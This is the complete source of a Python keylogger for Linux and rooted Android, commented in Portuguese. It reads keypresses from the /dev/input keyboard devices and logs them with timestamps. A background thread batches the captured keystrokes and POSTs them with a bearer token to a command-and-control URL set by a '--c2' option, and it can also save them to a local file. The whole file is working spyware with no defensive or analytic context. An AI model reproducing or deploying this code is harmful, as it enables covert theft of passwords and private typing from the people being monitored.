#!/usr/bin/env python3
# agent_linux.py — keylogger para Linux (e Android com root/Termux) lendo /dev/input/event*
# Precisa de permissao de leitura nos eventos (root, grupo input ou chmod).
# Uso: sudo python3 agent_linux.py --c2 http://host:8080/ingest --token X
import argparse
import json
import os
import queue
import select
import struct
import threading
import time
import urllib.request

EV_KEY = 1
KEY_NAMES = {
    1: "<esc>", 2: "1", 3: "2", 4: "3", 5: "4", 6: "5", 7: "6", 8: "7", 9: "8", 10: "9", 11: "0",
    14: "<backspace>", 15: "<tab>", 16: "q", 17: "w", 18: "e", 19: "r", 20: "t", 21: "y",
    22: "u", 23: "i", 24: "o", 25: "p", 26: "[", 27: "]", 28: "<enter>", 29: "<ctrl>",
    30: "a", 31: "s", 32: "d", 33: "f", 34: "g", 35: "h", 36: "j", 37: "k", 38: "l",
    39: ";", 40: "'", 41: "`", 42: "<shift>", 43: "\\", 44: "z", 45: "x", 46: "c", 47: "v",
    48: "b", 49: "n", 50: "m", 51: ",", 52: ".", 53: "/", 54: "<shift_r>", 57: " ",
    103: "<up>", 105: "<left>", 106: "<right>", 108: "<down>", 111: "<delete>",
}
EVENT_FMT = "llHHi"  # struct input_event (64-bit): tv_sec, tv_usec, type, code, value
EVENT_SIZE = struct.calcsize(EVENT_FMT)
buf = queue.Queue()


def worker(c2, token, local, interval):
    while True:
        time.sleep(interval)
        batch = []
        while not buf.empty() and len(batch) < 500:
            batch.append(buf.get())
        if not batch:
            continue
        if local:
            try:
                with open(local, "a", encoding="utf-8") as f:
                    for r in batch:
                        f.write(json.dumps(r, ensure_ascii=False) + "\n")
            except OSError:
                pass
        if not c2:
            continue
        data = json.dumps(batch, ensure_ascii=False).encode("utf-8")
        req = urllib.request.Request(c2, data=data, method="POST")
        req.add_header("Content-Type", "application/json")
        req.add_header("Authorization", "Bearer " + token)
        try:
            urllib.request.urlopen(req, timeout=20).read()
        except Exception:
            pass


def keyboard_devices():
    out = []
    try:
        names = sorted(os.listdir("/dev/input"))
    except OSError:
        return out
    for n in names:
        if not n.startswith("event"):
            continue
        p = "/dev/input/" + n
        try:
            fd = os.open(p, os.O_RDONLY | os.O_NONBLOCK)
        except OSError:
            continue
        # nome do device em /sys/class/input/eventX/device/name
        tag = ""
        try:
            with open("/sys/class/input/%s/device/name" % n) as f:
                tag = f.read().strip()
        except OSError:
            pass
        low = tag.lower()
        if "keyboard" in low or "kbd" in low or "gpio-keys" in low or "pmic" in low:
            out.append((fd, n, tag))
        else:
            os.close(fd)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--c2", default="")
    ap.add_argument("--token", default="")
    ap.add_argument("--local", default="")
    ap.add_argument("--interval", type=float, default=15.0)
    a = ap.parse_args()
    devs = keyboard_devices()
    if not devs:
        raise SystemExit("nenhum teclado em /dev/input (rode como root ou no grupo input)")
    threading.Thread(target=worker, args=(a.c2, a.token, a.local, a.interval), daemon=True).start()
    fds = {fd: (name, tag) for fd, name, tag in devs}
    while True:
        ready, _, _ = select.select(list(fds), [], [], 1.0)
        for fd in ready:
            try:
                data = os.read(fd, EVENT_SIZE * 64)
            except OSError:
                continue
            for off in range(0, len(data) - EVENT_SIZE + 1, EVENT_SIZE):
                _sec, _usec, etype, code, value = struct.unpack(EVENT_FMT, data[off:off + EVENT_SIZE])
                if etype == EV_KEY and value == 1:
                    ch = KEY_NAMES.get(code) or ("<key%d>" % code)
                    name, tag = fds[fd]
                    buf.put({"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "app": "linux",
                             "kind": "key", "code": code, "text": ch, "dev": name, "devname": tag})


if __name__ == "__main__":
    main()
